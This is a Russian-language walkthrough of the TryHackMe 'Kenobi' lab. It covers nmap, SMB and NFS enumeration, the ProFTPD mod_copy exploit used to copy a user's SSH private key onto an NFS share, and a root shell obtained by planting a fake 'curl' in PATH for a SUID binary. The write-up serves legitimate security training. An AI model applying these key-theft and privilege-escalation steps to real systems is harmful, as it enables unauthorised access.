# Kenoby

*****

<https://tryhackme.com/room/kenobi>
Основная задача - разведка через SMB, внедрение через эксплуатацию уязвимостей, эскалация прав через бинарники с SUID правами.


1. Проведение разведки с nmap на предмет наличия открытых портов:

``sudo nmap -T 4 $IP-ADDRESS #``Обнаружены открытые порты 80, 111, 22, 21, 445, 139, 42729

2. Сканируем со стандартными скриптами для определения версий сервисов, ПО и прочей информации:

``sudo nmap -A 111,80,445,22,21,139,42729 $IP-ADDRESS``
Получаем сведения о версии ProFTTPD сервера.

3. Проводим enumeration SMB с помощью стандартных nse скриптов: 

``nmap --script=smb-enum-shares.nse,smb-enum-users.nse -p 445 $IP-ADDRESS``

4. Подключаемся к шаре 

``smbclient //$IP_ADDRESS/anonymous -N``
получаем файл log.txt в котором находим информацию о том, что ранее был сгенерирована пара ключей, очевидно для доступа через ssh. Кроме того, получена информация о ProFTPD серверве и об NFS который работает через 111 порт с помощью RPC. 

5. Проводим  enumeration NFS:

``nmap -p 111 --script=nfs-ls,nfs-statfs,nfs-showmount $IP_ADDRESS``
Получаем информацию о том, что /var смонтирована в NFS.

6. Эксплойтим ProFTPD. В [exploit-db](https://www.exploit-db.com/exploits/39161) находим уязвимость ProFTPD модуля mod_copy_module. 

Этот модуль позволяет копировать файлы из одной директории в другую на ProFTPD сервере без авторизации на самом сервере. Осуществляется это с помощью команд SITE CPFR (источник) и SITE CPTO (назначение).

7. Так как директория /var расшарена через NFS, установим значение SITE SPFR в ~/.ssh/id_rsa , а SITE CPTO в /var/id_rsa
8. Далее монтируем /var с удаленной машины к себе:

	mkdir /mnt/kenobiNFS
	mount machine_ip:/var /mnt/kenobiNFS
	ls -la /mnt/kenobiNFS
 
 

9. Выставляем права chmod 600 /mnt/id_rsa и подключаемся к системе: 

ssh -i /mnt/id_rsa kenoby@$IP_ADDRESS
	

10. Ищем бинарники с SUID/GUID правами:

``find / -type f -a \( -perm -u+s -o -perm -g+s \) -exec ls -l {} \; 2> /dev/null``
Находим несвойственный бинарник /usr/bin/menu

11. Программой strings просматриваем текстовое содержимое /usr/bin/menu находим то, что она вызывает:

	curl -I localhost
	uname -r
	ifconfig
Видно, что вышеуказанные бинарники определены в составе /usr/bin/menu без кавычек, следовательно мы можем их подменить. 

12. Делать будем через добавление в PATH нужно директории где положим payload вместо curl.

	cd /tmp
	echo /bin/sh > curl
	chmod 777 curl 
	export PATH=/tmp:$PATH

Запускаем /usr/bin/menu выбираем пункт с curl -> получаем root shell 

